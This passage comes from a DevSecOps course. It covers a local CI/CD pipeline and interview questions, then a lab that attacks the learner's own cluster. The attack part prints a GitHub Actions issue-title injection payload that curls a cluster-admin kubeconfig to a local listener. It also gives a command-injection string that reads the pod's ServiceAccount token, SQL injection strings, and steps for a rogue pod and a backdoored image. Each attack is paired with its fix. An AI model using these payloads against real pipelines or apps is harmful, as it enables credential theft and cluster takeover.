  Stg --> Approve{Manual<br/>approval}
  Approve --> Prod[Deploy to prod<br/>by digest]
  Prod --> Mon[Monitor + alert]
```

### Commands you used in Part 1

| Command | What it does |
|---|---|
| `make doctor` | Checks the machine: tools, versions, Docker, RAM, ports, gh login |
| `make up` / `make down` | Create / delete the registry and the kind cluster |
| `make status` | Dashboard: registry, cluster, runner, what runs in `dev` and `prod` |
| `make test` | Unit tests (pytest) in a container |
| `make build push` | Build the image, push it, print its digest |
| `make deploy-insecure` | Deploy the Part 1 manifests to `dev` by hand |
| `make runner-install` / `make runner-start` | Register / start the self-hosted runner for this repo |
| `gh secret set KUBECONFIG_ADMIN` | Store the cluster credential as a repo secret |
| `git push` then `gh run watch` | Trigger the pipeline and follow it live |
| `gh run list` / `gh run view <id> --log` | List past runs / read a run's full log |
| `kubectl -n dev get pods` | See the app's pods |
| `kubectl -n dev rollout restart deploy/kubenotes` | Force a fresh pod with the same image |
| `curl localhost:8080/version` | Talk to the running app |

### What a pipeline needs (checklist)

To build this kind of pipeline anywhere, you always need these six things:

1. **Source repo** with the code, the Dockerfile and the deployment manifests (here: your `practice-lab-<name>`).
2. **Pipeline definition**: the workflow YAML (here: `10-ci-insecure.yml`).
3. **A runner** that can reach both the registry and the cluster.
4. **A registry** to store images.
5. **A cluster** (or any runtime) to deploy to.
6. **Credentials** for the runner to push and deploy, ideally short-lived (Part 3).

### Check yourself

You're ready for Part 2 if you can answer these without looking:

1. What triggers the pipeline, and where does the job actually run?
2. Why couldn't a GitHub-hosted (cloud) runner deploy to your kind cluster?
3. What stops a broken commit from being deployed?
4. Why did an empty commit *not* give you a new pod? (Hint: `:dev`.)
5. Which file holds the cluster credential, and how long is it valid for?
6. Name the cloud services that would replace kind, the local registry and the kubeconfig secret.

<details>
<summary><b>Show answers</b> (try first, then check)</summary>

**1. What triggers the pipeline, and where does the job run?**
A push to `main` (`on: push: branches: [main]`), or a manual run
(`workflow_dispatch`). The job runs on **your self-hosted runner on your own
machine** (`runs-on: [self-hosted, devsecops]`), not on GitHub's servers.
GitHub only decides *when* to run; your machine does the work.

**2. Why couldn't a GitHub-hosted runner deploy to your kind cluster?**
The cluster (`127.0.0.1:6443`) and the registry (`localhost:5001`) exist only
on your machine. A GitHub-hosted runner is a VM in GitHub's cloud, where
`localhost` means *that VM*. It has no network path to your laptop, so it can
reach neither. That is why Lab 4 puts the runner on your machine.

**3. What stops a broken commit from being deployed?**
The **Test** step (`make test`) runs before build and deploy. If a test fails,
the job stops and nothing is built or deployed. `kubectl rollout status
--timeout=120s` is a second safety net: if the new pod never becomes ready,
the run fails. Tests are the *only* gate in Part 1; Part 3 adds security scans.

**4. Why did an empty commit not give you a new pod?**
No code changed, so the image is identical, and the pipeline always deploys
the same **mutable tag** `kubenotes:dev`. Kubernetes sees the Deployment is
`unchanged` and keeps the old pod. Even a real code change would not roll out
on its own for the same reason: the weakness `(!) mutable tag, not a digest`,
fixed in Part 3 by deploying **by digest** (`@sha256:…`).

**5. Which file holds the cluster credential, and how long is it valid?**
The **kubeconfig** for the `kind-devsecops` context. Lab 5 exports it and
stores it as the GitHub secret **`KUBECONFIG_ADMIN`**; each run writes it to
`/tmp/kubeconfig` on the runner. It holds a **cluster-admin client certificate
valid for about a year** (kubeadm's default) that cannot easily be revoked.
Whoever copies it controls the cluster for that whole time: Part 2's attack A1
steals it, and Part 3 (Lab 12) replaces it with short-lived OIDC tokens.

**6. Which cloud services would replace kind, the registry and the kubeconfig secret?**

| In this lab | In the cloud |
|---|---|
| kind cluster | Amazon EKS, Azure AKS, Google GKE |
| `localhost:5001` registry | Amazon ECR, Azure ACR, Google Artifact Registry, GHCR |
| `KUBECONFIG_ADMIN` secret | GitHub **OIDC federation** with the cloud's identity service (AWS IAM role for GitHub OIDC, Azure workload identity federation, GCP Workload Identity Federation): short-lived tokens, no stored secret |

</details>

### Interview questions — Part 1

Questions like these come up in DevOps, platform and DevSecOps interviews.
Everything you need to answer them, you did in Part 1. Answer out loud first,
then open the model answer. Interviewers care less about exact wording than
about whether you can **explain why** and give a **real example**.

#### Fundamentals

**1. What is CI/CD? What's the difference between continuous delivery and continuous deployment?**

<details><summary>Model answer</summary>

**CI (continuous integration):** every change is merged often and automatically
built and tested, so problems show up minutes after a push. **Continuous
delivery:** every change that passes is *ready* to release, but a human presses
the button for production. **Continuous deployment:** every change that passes
goes to production automatically, with no human step. *Example:* our Part 1
pipeline does CI plus continuous deployment to `dev` on every push to `main`.
</details>

**2. Explain workflow, job, step and runner in GitHub Actions.**

<details><summary>Model answer</summary>

A **workflow** is the YAML file in `.github/workflows/` plus its triggers
(`on:`). It contains one or more **jobs**; each job runs on one **runner** (the
machine that executes it, chosen with `runs-on:`). A job is a list of
**steps**, each either a shell command (`run:`) or a reusable action
(`uses:`). Jobs run in parallel unless one `needs:` another.
</details>

**3. Image vs container vs registry?**

<details><summary>Model answer</summary>

An **image** is the packaged, read-only template (app + dependencies), built
from a Dockerfile. A **container** is a running instance of an image. A
**registry** stores and serves images (ECR, ACR, Artifact Registry, GHCR,
Docker Hub; in our lab, `localhost:5001`). The pipeline pushes to the
registry; the cluster pulls from it.
</details>

**4. Why use a multi-stage Dockerfile?**

<details><summary>Model answer</summary>

The first stage has the build tools (compilers, pip, headers); the final stage
copies in only what's needed to *run*. The result is a smaller image with fewer
packages, which means faster pulls and a smaller attack surface (fewer CVEs).
</details>

**5. Pod vs Deployment vs Service in Kubernetes?**

<details><summary>Model answer</summary>

A **Pod** is one or more containers scheduled together; it is disposable. A
**Deployment** keeps the desired number of identical pods running and handles
rolling updates and rollbacks. A **Service** gives those pods one stable
network address and load-balances across them (in our lab a NodePort, reached
at `localhost:8080`).
</details>

**6. Is a namespace a security boundary?**

<details><summary>Model answer</summary>

Not on its own. A namespace is a naming and organisation boundary. It becomes a
real security boundary only when combined with **RBAC** (who can do what in it),
**Pod Security** (what pods may run), **NetworkPolicies** (who can talk to
whom) and **resource quotas**. Our `dev` and `prod` namespaces start with none
of these, which is exactly what Part 2 exploits. In production, `dev` and
`prod` usually live in separate clusters or cloud accounts.
</details>

#### Applied

**7. GitHub-hosted vs self-hosted runners: when would you use each, and what are the risks?**

<details><summary>Model answer</summary>

**GitHub-hosted:** a fresh VM per job, patched by GitHub, nothing to maintain,
but it can only reach public endpoints. **Self-hosted:** needed when the job
must reach private networks (a private cluster, an internal registry), or needs
special hardware. *Risk:* it runs whatever the workflow says, on your network,
and a non-ephemeral runner keeps state between jobs. Never attach one to a
public repo where fork pull requests can trigger it. Prefer ephemeral runners
(one job, then destroyed), e.g. Actions Runner Controller on Kubernetes.
</details>

**8. How should a pipeline authenticate to a cluster or cloud? What's wrong with storing a kubeconfig as a secret?**

<details><summary>Model answer</summary>

A stored kubeconfig or access key is **long-lived** (ours: cluster-admin for
about a year), usually **over-privileged**, and anyone who reads it once keeps
access. The better pattern is **OIDC federation**: GitHub issues a short-lived
signed token for each run, and the cloud (or cluster) trusts tokens only from a
specific repo and branch, exchanging them for minutes-long, least-privilege
credentials. Nothing is stored, so there's nothing to steal. Part 3, Lab 12
builds this.
</details>

**9. Image tag vs digest: why does it matter?**

<details><summary>Model answer</summary>

A **tag** (`:dev`, `:latest`, `:1.4`) is a movable label; anyone with push
access can point it at a different image. A **digest** (`@sha256:…`) is the
hash of the image content and can never change. Deploying by digest guarantees
that what runs is exactly what was built, scanned and approved. It also makes
every deploy a visible change, so Kubernetes always rolls out the new version.
</details>

**10. How does a Deployment roll out a new version, and how do you roll back?**

<details><summary>Model answer</summary>

Changing the pod template (for example the image) triggers a **rolling
update**: new pods start, and old ones are removed once the new ones are ready,
following `maxSurge`/`maxUnavailable`. `kubectl rollout status` waits for it to
finish; readiness probes decide when a pod counts as ready. To roll back:
`kubectl rollout undo deploy/<name>` (or `--to-revision=N`), or, in GitOps,
revert the commit.
</details>

**11. Your pipeline is green, but the running pod didn't change. How do you troubleshoot?**

<details><summary>Model answer</summary>

Check the deploy log: does it say `deployment ... unchanged`? Compare the
deployed image with what was built: `kubectl get deploy -o
jsonpath='{..image}'` and the pod's `imageID`. The classic cause is a
**mutable tag**: the same tag means an unchanged spec, so no rollout (exactly
what you saw in Lab 5). Fixes: deploy by digest or a unique tag per commit
(the commit SHA); short-term, `kubectl rollout restart`. Also check
`imagePullPolicy`, because a node may reuse a cached image under the same tag.
</details>

**12. What does "build once, deploy many" mean?**

<details><summary>Model answer</summary>

Build the image **once**, then promote that *same* artifact (same digest)
through dev → staging → prod, changing only configuration. Rebuilding per
environment can produce a different image than the one you tested. It also
keeps a clear audit trail: prod runs the exact digest that passed every check.
</details>

#### Design and senior-level

**13. Design a CI/CD pipeline for a team deploying to EKS (or AKS/GKE).**

<details><summary>Model answer</summary>

Pull request → CI runs lint, unit tests, SAST, dependency and secret scans →
review and merge to `main` → build the image once, scan it, generate an SBOM,
sign it, push to ECR → deploy to `dev` using OIDC (no stored keys) → automated
smoke tests → staging → **manual approval** (GitHub Environments with required
reviewers) → prod, deployed **by digest** → monitoring and alerts on the
rollout. On the cluster side: admission policies (Gatekeeper/Kyverno) so only
signed images from your registry can run, and Pod Security `restricted`.
</details>

**14. Push-based deployment (kubectl from CI) vs GitOps (Argo CD/Flux): trade-offs?**

<details><summary>Model answer</summary>

**Push** (what Part 1 does): simple, but CI needs cluster credentials, and the
cluster can drift from git without anyone noticing. **GitOps / pull:** an agent
*inside* the cluster pulls the desired state from git and keeps it in sync. CI
never needs cluster credentials, drift is corrected automatically, and git is
the audit log (rollback = `git revert`). The cost is another system to run and
learn. Most teams at scale choose GitOps for clusters.
</details>

**15. Our workflow has `permissions: write-all` and `uses: actions/checkout@v5`. What would you change, and why?**

<details><summary>Model answer</summary>

Set the `GITHUB_TOKEN` to **least privilege**: `permissions: contents: read` at
the top, and grant more only to the job that needs it (e.g. `id-token: write`
for OIDC). **Pin actions to a full commit SHA** instead of a tag, because a tag
can be moved to malicious code (a supply-chain attack) and the job runs with
your secrets. Tools like Dependabot can keep the pinned SHAs up to date.
Part 3, Lab 14 does both.
</details>

**16. How would you keep a pipeline fast as the project grows?**

<details><summary>Model answer</summary>

Cache dependencies and Docker layers (order the Dockerfile so rarely-changing
layers come first), run independent jobs in parallel (tests and scans), only run
what changed (path filters, monorepo tooling), use smaller base images, and
fail fast: put the cheapest checks first. Measure before optimising: look at
which steps actually take the time.
</details>


### References for Part 1

- [GitHub Actions documentation](https://docs.github.com/en/actions)
- [Workflow syntax for GitHub Actions](https://docs.github.com/en/actions/reference/workflows-and-actions/workflow-syntax)
- [Self-hosted runners](https://docs.github.com/en/actions/concepts/runners/self-hosted-runners)
- [Using secrets in GitHub Actions](https://docs.github.com/en/actions/how-tos/write-workflows/choose-what-workflows-do/use-secrets)
- [kind: quick start](https://kind.sigs.k8s.io/docs/user/quick-start/)
- [kind: local registry](https://kind.sigs.k8s.io/docs/user/local-registry/)
- [Kubernetes Deployments](https://kubernetes.io/docs/concepts/workloads/controllers/deployment/)
- [Kubernetes Namespaces](https://kubernetes.io/docs/concepts/overview/working-with-objects/namespaces/)
- [Kubernetes Services](https://kubernetes.io/docs/concepts/services-networking/service/)
- [Docker multi-stage builds](https://docs.docker.com/build/building/multi-stage/)
- [pytest](https://docs.pytest.org/)
- [Cloud equivalents: Amazon EKS](https://docs.aws.amazon.com/eks/)
- [Cloud equivalents: Azure AKS](https://learn.microsoft.com/en-us/azure/aks/)
- [Cloud equivalents: Google GKE](https://cloud.google.com/kubernetes-engine/docs)
- [Cloud equivalents: Amazon ECR](https://docs.aws.amazon.com/ecr/)
- [GitOps: Argo CD](https://argo-cd.readthedocs.io/)
- [GitOps: Flux](https://fluxcd.io/flux/)

### What's wrong with it (the Part 2 preview)

- the runner executes on your machine with broad access
- the cluster credential is a long-lived, all-powerful secret
- nothing scans the code, dependencies, image, or manifests
- the deployment runs as root with a powerful token inside the pod
- images deploy by a **mutable tag**, so "what's running" can change silently

## Before Part 2 — the OWASP lists you'll meet

Part 2 labels every attack with an **OWASP** risk ID, like `CICD-SEC-4` or
`A05:2025`. Read this once so those labels mean something.

**OWASP** (the Open Worldwide Application Security Project) is a non-profit
that publishes free, community-written security standards. Its **Top 10**
lists are the most common way the industry names security risks, so you'll see
them in job interviews, audits, scanner reports and security tickets.

This course uses two of them.

### 1. OWASP Top 10 CI/CD Security Risks (the main list for this course)

Risks in **how software is built and delivered**: the pipeline, its
credentials and its artifacts.

| ID | Risk | In plain words | In this course |
|---|---|---|---|
| CICD-SEC-1 | Insufficient Flow Control Mechanisms | Code can reach production without review or approval | Partly: `prod` environment with reviewers (`21-cd.yml`), branch protection |
| CICD-SEC-2 | Inadequate Identity and Access Management | Too many accounts, too much access, identities nobody manages | Partly: per-environment OIDC identities (Lab 12) |
| CICD-SEC-3 | Dependency Chain Abuse | Malicious or compromised packages pulled into the build | Partly: Trivy dependency scan (`make scan-deps`), pinned dependencies |
| **CICD-SEC-4** | **Poisoned Pipeline Execution (PPE)** | An attacker gets *their* commands run by your pipeline | ✔ **Attack A1** (Labs 6–8), fixed in Labs 13–14 |
| CICD-SEC-5 | Insufficient Pipeline-Based Access Controls (PBAC) | A pipeline job can do far more than its task needs | Partly: `permissions: write-all` → least privilege (Lab 14) |
| **CICD-SEC-6** | **Insufficient Credential Hygiene** | Long-lived, over-powered, easy-to-leak secrets | ✔ **Attack A1** steals `KUBECONFIG_ADMIN`, fixed by OIDC (Lab 12) |
| CICD-SEC-7 | Insecure System Configuration | Runners, registries and CI servers set up insecurely | Partly: self-hosted runner risks, kube-bench (Lab 16b) |
| CICD-SEC-8 | Ungoverned Usage of 3rd Party Services | Third-party actions and integrations with unchecked access | Partly: actions pinned to commit SHAs (Lab 14) |
| **CICD-SEC-9** | **Improper Artifact Integrity Validation** | Nothing proves the artifact you deploy is the one you built | ✔ **Attack A3**, fixed by digests + cosign (Labs 16–17) |
| **CICD-SEC-10** | **Insufficient Logging and Visibility** | Attacks happen and nobody can see them | ✔ **Part 4**: audit log, detection, alerts |

### 2. OWASP Top 10 (web applications), 2025 edition

Risks in the **application itself**. The 2025 edition is the current one;
older material uses the 2021 numbers (for example, Injection was **A03:2021**
and is **A05:2025**).

| ID | Risk | In this course |
|---|---|---|
| A01:2025 | Broken Access Control | Partly: over-broad RBAC in the Part 1 pod (A2), tight RBAC in Part 3 |
| A02:2025 | Security Misconfiguration | ✔ The insecure Part 1 pod and cluster (A2), hardened in Part 3 |
| A03:2025 | Software Supply Chain Failures | ✔ A1 and A3; SCA, SBOM and signing in Part 3 |
| A04:2025 | Cryptographic Failures | Not covered |
| **A05:2025** | **Injection** | ✔ **Attack A4**: command injection + SQL injection (Lab 10b) |
| A06:2025 | Insecure Design | Not covered directly |
| A07:2025 | Authentication Failures | Not covered |
| A08:2025 | Software or Data Integrity Failures | ✔ A3: an unsigned image deployed; fixed with cosign (Lab 17) |
| A09:2025 | Security Logging & Alerting Failures | ✔ Part 4: detection and alerting |
| A10:2025 | Mishandling of Exceptional Conditions | Not covered |

### Other OWASP resources in this course

| Resource | What it is | Where |
|---|---|---|
| **OWASP ZAP** | A free dynamic scanner (DAST) that attacks a running web app | Lab 17b, `make dast` |
| **OWASP ASVS** | A detailed checklist of security requirements for applications | Referenced in `docs/architecture.md` |
| **OWASP Top 10 for LLM Applications** | Risks of apps that use AI models (prompt injection, data leaks…) | Relevant to the AI tools in Part 4 |
| **OWASP CI/CD Security Cheat Sheet** | Practical hardening advice for pipelines | Good companion to Part 3 |

You'll also see **CWE** IDs in scanner output (for example CWE-89 for SQL
injection). CWE is a catalogue of weakness types run by MITRE, not OWASP; the
OWASP lists group many CWEs into each risk.

**Links:**
[OWASP Top 10 CI/CD Security Risks](https://owasp.org/www-project-top-10-ci-cd-security-risks/) ·
[OWASP Top 10:2025](https://owasp.org/Top10/2025/) ·
[OWASP CI/CD Security Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/CI_CD_Security_Cheat_Sheet.html) ·
[OWASP ZAP](https://www.zaproxy.org/) ·
[OWASP ASVS](https://owasp.org/www-project-application-security-verification-standard/) ·
[OWASP Top 10 for LLM Applications](https://genai.owasp.org/llm-top-10/) ·
[CWE (MITRE)](https://cwe.mitre.org/)

**Next:** [Part 2 — Attack it →](#part-2--attack-it-how-each-hack-works-step-by-step) · [↑ Contents](#contents)


---

# Part 2 — Attack it: how each hack works, step by step

This is the chapter students ask about most, so here is **how each attack
actually works**, not just the command to run. Full command list:
[Part 2 — the exact copy-paste lab steps](#part-2--the-exact-copy-paste-lab-steps) (below). Read [`attack/README.md`](attack/README.md)
first.

Each attack maps to an OWASP CI/CD Top-10 risk and is fixed later in Part 3. New to these labels? Read [the OWASP lists](#before-part-2--the-owasp-lists-youll-meet) first.

### 4.0 The attacker box

```bash
attack/attacker-box.sh start      # listens on 127.0.0.1:9000, saves to attack/loot/
```

This is a stand-in for "the attacker's server on the internet." It is a tiny
Python HTTP server that writes **anything sent to it** into `attack/loot/` with
a timestamp. In a real breach this box would be on the internet; the mechanism
is identical. Keeping it on `127.0.0.1` is what makes this safe to practise.

---

### 4.1 Attack A1 — poison the pipeline, steal the cluster credential
**OWASP CICD-SEC-4 (Poisoned Pipeline Execution) + SEC-6 (insufficient credential hygiene).**

This is the headline attack: **one GitHub issue title steals a full
cluster-admin credential.** Here is the whole chain.

**The vulnerable code.** Part 2 adds a "ChatOps" bot
(`attack/workflows/90-chatops-vulnerable.yml`): open an issue whose title
starts with `/status` and it reports cluster status. To do that it keeps the
admin kubeconfig in the job's environment, and — the bug — it drops the
issue **title** straight into a shell:

```yaml
run: |
  echo "Running command: ${{ github.event.issue.title }}"
  echo "$KUBECONFIG_ADMIN" > /tmp/kc && export KUBECONFIG=/tmp/kc
  kubectl -n dev get pods || true
```

GitHub Actions substitutes `${{ github.event.issue.title }}` into the script
**as text, before the shell runs.** So whatever you type as the title becomes
part of the command.

**Step 1 — see the breakout locally (Lab 6), no GitHub needed.** The payload
(`attack/a1-pipeline-injection/payload.txt`) is:

```
/status"; curl -s --data-binary "$KUBECONFIG_ADMIN" http://127.0.0.1:9000/kubeconfig ; echo "
```

Read it as the shell does. The workflow line becomes:

```sh
echo "Running command: /status"; curl -s --data-binary "$KUBECONFIG_ADMIN" http://127.0.0.1:9000/kubeconfig ; echo ""
```

The `";` **closes the `echo`** and starts a new command. That new command
`curl`s the secret kubeconfig to the attacker box. The trailing `; echo "`
swallows the leftover quote so nothing looks broken. `prove-injection-locally.sh`
runs this exact line with a fake secret so you watch the request hit your
attacker box — proof of the breakout before you ever touch GitHub.

**Step 2 — arm it (Lab 7).** Copy `90-chatops-vulnerable.yml` into
`.github/workflows/` and push. The bot is now live on your repo.

**Step 3 — fire it (Lab 8).** `attack/a1-pipeline-injection/exploit.sh` opens an
issue whose **title is the payload**. GitHub sees a new issue → triggers the
workflow → your self-hosted runner executes the injected `curl` → the admin
kubeconfig lands in `attack/loot/`. Watch it arrive:

```bash
attack/attacker-box.sh tail      # the kubeconfig arrives
ls attack/loot/                  # the stolen credential, on disk
cp attack/loot/*kubeconfig* /tmp/stolen-kubeconfig
```

**What you proved.** An attacker who can only *open an issue* — no write access,
no secrets — just walked away with a **full, non-expiring cluster-admin
credential.** Two mistakes combined: untrusted input in a shell (SEC-4) and a
long-lived all-powerful secret sitting in the job (SEC-6).

> **Fixed in Part 3:** Lab 13 removes the injection (pass input through `env:`,
> never into a shell). Lab 12 removes the *prize* — no long-lived kubeconfig
> exists any more; the pipeline authenticates with short-lived OIDC tokens.

---

### 4.2 Attack A2 — own the workload, then the namespace
**OWASP CICD-SEC-6.**

Now use that stolen credential (or the admin one, while learning) against the
**running pod.** The Part 1 deployment runs as root, has a writable filesystem,
and mounts an over-privileged ServiceAccount token.

```bash
attack/a2-pod-compromise/exploit.sh /tmp/stolen-kubeconfig dev
```

The script walks the full takeover, step by step:

1. **Who am I?** `exec` into the pod and run `id` → `uid=0(root)`. The container
   runs as root, so a code-exec bug in the app is instantly root-in-container.
2. **Steal the token.** Read
   `/var/run/secrets/kubernetes.io/serviceaccount/token` — the pod's mounted
   ServiceAccount token. Part 1 mounts it even though the app never uses it.
3. **What can the token do?** `kubectl --token=<stolen> auth can-i --list` —
   Part 1 gave this ServiceAccount `*` on `*`: it can do almost **anything in
   the namespace.**
4. **Read secrets** with the stolen token.
5. **Persistence** — launch a **new rogue pod** (stand-in for a crypto-miner or
   reverse shell) using the stolen token.
6. **Proof** — write `/owned.txt` inside the app's **writable** root filesystem.

A foothold in one pod became control of the whole namespace, because the
workload handed over the keys.

> **Fixed in Part 3:** Lab 11 hardens the workload (non-root, read-only FS,
> `automountServiceAccountToken: false` → **no token to steal**, tight RBAC).
> Lab 15 enforces Pod Security `restricted` cluster-wide; Lab 16 adds Gatekeeper
> admission so a rogue pod is refused.

---

### 4.3 Attack A3 — swap the image without touching git
**OWASP CICD-SEC-9 (artifact integrity).**

The Part 1 pipeline deploys the **mutable tag** `:dev`. Anyone who can push to
the registry can replace what `:dev` points at — no pull request, no pipeline,
no trace in git.

```bash
attack/a3-image-tampering/exploit.sh dev
```

Step by step the script:

1. Builds a **backdoored image** (`Dockerfile.backdoor` — the real app plus a
   planted `/BACKDOOR` file) and **pushes it over the same `:dev` tag.**
2. Restarts the deployment so it pulls the swapped image.
3. Proves the running pod is now the attacker's build (`cat /BACKDOOR`).

"What is deployed" is no longer "what you reviewed." The tag lied.

> **Fixed in Part 3:** Lab 11/CD deploys by **digest** (a hash of the exact
> bytes — it cannot be moved). Lab 17 **signs** each image with cosign and
> **verifies** the signature before deploy. Lab 16 has Gatekeeper require a
> digest in `prod`, so nobody can `kubectl set image …:hotfix` around the
> pipeline.

---

### 4.4 Attack A4 — break in through the app itself (RCE + SQLi)
**OWASP Web Top 10 A05:2025 Injection (A03:2021).**

A1–A3 attacked the CI/CD *system*. A4 attacks the **application** — over plain
`curl`, with **no stolen credential at all**. It's the reminder that hardening
the pipeline doesn't harden the code running at the end of it.

Arm it first (`attack/a4-app-injection/arm.sh`) — this plants a vulnerable debug
module into the app, rebuilds, and redeploys the insecure workload with
`INSECURE_MODE=1`. Then:

```bash
attack/a4-app-injection/exploit.sh
```

**RCE (command injection).** The `/admin/diag?host=` endpoint runs `ping <host>`
in a shell. The payload `host=;cat /var/run/secrets/kubernetes.io/serviceaccount/token`
ends the ping and starts the attacker's command, so the app reads its **own
mounted ServiceAccount token** and returns it over HTTP — the exact prize A2
stole, now through the app's front door with nothing but curl.

**SQLi.** The `/api/search?q=` endpoint concatenates `q` into the query. `' OR
'1'='1` dumps every note; `' UNION SELECT 1,name,sql FROM sqlite_master--` reads
the schema. Arbitrary SQL, straight from a query string.

> **Fixed in Part 3:** the parameterised query already in `app.py` kills the
> SQLi; removing the debug route kills the RCE; and — defence in depth — the
> hardened pod runs non-root with **no token mounted**, so even a working RCE
> reads nothing. Lab 14's `make scan-sast` (Semgrep + Bandit) flags both the
> `shell=True` and the raw SQL as soon as the module sits in `app/` — the gate
> catches it before it ever ships.

---

### 4.5 Clean up

```bash
attack/reset.sh                   # remove rogue pod, marker files, loot/
attack/attacker-box.sh stop
```

Keep the vulnerable ChatOps workflow for now — Part 3 deletes it in Lab 13, and
in Part 4 you re-run these attacks against the hardened cluster to watch them
**fail or get caught.**

### The scoreboard

| Attack | OWASP CI/CD | The lesson |
|---|---|---|
| A1 injection → stolen kubeconfig | SEC-4, SEC-6 | untrusted input in a pipeline = remote code execution; long-lived creds = total loss |
| A2 pod & namespace takeover | SEC-6 | a weak workload hands the cluster to anyone who reaches it |
| A3 image swap | SEC-9 | mutable tags mean "deployed" ≠ "reviewed" |
| A4 app RCE + SQLi | A05:2025 (Web) | the app is attack surface too; input in a shell or SQL reads pod secrets / the DB |

---



---

# Part 2 — the exact copy-paste lab steps

> **Only ever against your own cluster.** Everything here targets your kind
> cluster and a listener on `127.0.0.1`. Nothing leaves your machine. You do
> this to understand the defences in Part 3 — read `attack/README.md` first.

**What this part is:** you have a working pipeline; now you prove it isn't safe.
Three attacks, each mapping to an OWASP CI/CD Top-10 risk, each fixed later in
Part 3. For the *why each attack works* explanation in plain English, see
[Part 2 — how each hack works](#part-2--attack-it-how-each-hack-works-step-by-step) above — this section is the hands-on version.

**The attacker box.** First start a stand-in for "the attacker's server":

```bash
attack/attacker-box.sh start      # listens on 127.0.0.1:9000, saves to attack/loot/
```

It is a tiny web server that writes **anything sent to it** into `attack/loot/`.
When a stolen secret shows up there, you've proven the exfiltration worked. It
stays on `127.0.0.1`, which is what makes practising this safe.

---

## Lab 6 — See the injection mechanism (no GitHub needed)

**What you're doing:** proving the core bug locally, with a *fake* secret,
before wiring up the real pipeline. **The bug:** a workflow drops an
attacker-controlled issue **title** straight into a shell command.

```bash
cat attack/a1-pipeline-injection/payload.txt
attack/a1-pipeline-injection/prove-injection-locally.sh
```

- The first command shows you the payload (a crafted issue title).
- The second runs the *exact* shell line the vulnerable workflow would run, with
  a fake secret, so you watch the breakout happen.

The payload is `/status"; <commands> ; echo "`. The `";` **closes** the
workflow's `echo` and starts a new command of the attacker's choosing — here, a
`curl` that sends the secret to your attacker box. This is **script injection**
(OWASP CICD-SEC-4). You should see a request land in `attack/loot/`.

---

## Lab 7 — Arm the vulnerable workflow

**What you're doing:** copying the deliberately-vulnerable "ChatOps" workflow
into your repo and pushing it, so GitHub will run it.

```bash
cp attack/workflows/90-chatops-vulnerable.yml .github/workflows/
git add .github/workflows/90-chatops-vulnerable.yml
git commit -m "add chatops bot"
git push
```

Read it: it keeps the admin kubeconfig in the job environment "to report
cluster status", and interpolates the issue title. Both are real, common
mistakes.

---

## Lab 8 — A1: poison the pipeline, steal the cluster credential

**What you're doing:** firing the attack for real. You open a GitHub issue whose
**title is the payload**. GitHub triggers the workflow → your self-hosted runner
executes the injected command → it exfiltrates the admin kubeconfig to your
attacker box.

```bash
attack/a1-pipeline-injection/exploit.sh     # opens the crafted issue via gh
attack/attacker-box.sh tail                 # watch the kubeconfig arrive
ls attack/loot/                             # the stolen credential
```

- `exploit.sh` opens the issue (it only *opens* it; the runner does the rest).
- `attacker-box.sh tail` streams the attacker box log — watch the kubeconfig
  appear (press Ctrl-C to stop watching).

You (as the attacker) now hold a **full cluster-admin kubeconfig** that never
expires. This is the worst case, and it came from one issue title. Save it to
use as the attacker in the next lab:

```bash
cp attack/loot/*kubeconfig* /tmp/stolen-kubeconfig
```

---

## Lab 9 — A2: own the workload and the namespace

**What you're doing:** using the stolen credential against the running pod. The
Part 1 deployment runs as **root**, has a **writable filesystem**, and mounts an
**over-privileged ServiceAccount token** — the script abuses all three.

```bash
attack/a2-pod-compromise/exploit.sh /tmp/stolen-kubeconfig dev
```

Step by step it shows: you are **root** in the container; you can read the
**mounted SA token**; that token can do almost anything in the namespace
(Part 1 gave it `*` on `*`); you use it to **read Secrets** and **launch a
rogue pod**; and you write a file to the app's **writable root filesystem** as
proof. A real attacker drops a miner or a reverse shell at that last step.

---

## Lab 10 — A3: swap the image without touching git

**What you're doing:** replacing what's running without any pull request or
pipeline run. The Part 1 pipeline deploys the **mutable** tag `:dev`; anyone who
can push to the registry can change what `:dev` points at.

```bash
attack/a3-image-tampering/exploit.sh dev
```

It builds a backdoored image, pushes it over `:dev`, restarts the deployment,
and proves the running pod is now the attacker's build. This is why "deploy by
tag" is unsafe and why Part 3 deploys by **digest** and **verifies a
signature**.

---

## Lab 10b — A4: break in through the app itself (RCE + SQLi)

**What you're doing:** attacking the *application*, not the pipeline — over plain
`curl`, with **no stolen credential at all**. A1–A3 abused the CI/CD system; this
is the other front door: **OWASP Top 10 A05:2025 Injection** (A03 in the 2021 list) in the running app. A
left-on debug endpoint runs your shell commands (RCE), and a legacy search
endpoint concatenates your input into SQL (SQLi).

First **arm** it — this plants the vulnerable routes into the app, rebuilds the
image, and redeploys the insecure Part 1 workload (which sets `INSECURE_MODE=1`):

```bash
attack/a4-app-injection/arm.sh
```

Now attack the live app:

```bash
attack/a4-app-injection/exploit.sh            # defaults to http://localhost:8080
```

What each step does:

- **A4.1 / A4.2 — RCE (command injection).** The `/admin/diag?host=` endpoint
  runs `ping <host>` in a shell. A `;` ends the ping and starts *your* command,
  so `host=;cat /var/run/secrets/.../token` makes the app read the **mounted
  ServiceAccount token** and hand it back over HTTP — the same prize A2 stole,
  but with nothing more than curl. You'll also see `id` (root), the secrets
  mount, and the environment.
- **A4.3 / A4.4 — SQLi.** The `/api/search?q=` endpoint formats `q` straight
  into the query. `q=' OR '1'='1` dumps **every** note; a `UNION SELECT` reads
  the database **schema** from `sqlite_master`. Proof you can run arbitrary SQL.

> This is why "the pipeline is secure" is not enough — **the app is attack
> surface too.** Part 3 closes it three ways: the parameterised query already in
> `app.py` (SQLi), removing the debug route (RCE), and — defence in depth — the
> hardened pod runs **non-root with no token to read**, so even a working RCE
> finds nothing. And `make scan-sast` (Lab 14) flags both the `shell=True` and
> the raw SQL the moment `insecure_demo.py` sits in `app/` — shift-left catching
> it before it ships.

Un-arm before moving on (so the scanners go green again in Part 3):

```bash
rm -f app/insecure_demo.py
```

---

## Clean up

**What you're doing:** removing the attack artifacts (rogue pod, marker files,
loot) so you can replay or move on cleanly.

```bash
attack/reset.sh
attack/attacker-box.sh stop
rm -f app/insecure_demo.py     # un-arm the A4 app vuln, if you armed it
```

---

### What you proved

| Attack | OWASP CICD | The lesson |
|--------|-----------|------------|
| A1 injection → stolen kubeconfig | SEC-4, SEC-6 | untrusted input in a pipeline = RCE; long-lived creds = total loss |
| A2 pod & namespace takeover | SEC-6 | a weak workload hands the cluster to anyone who reaches it |
| A3 image swap | SEC-9 | mutable tags mean "what's deployed" is not "what you reviewed" |
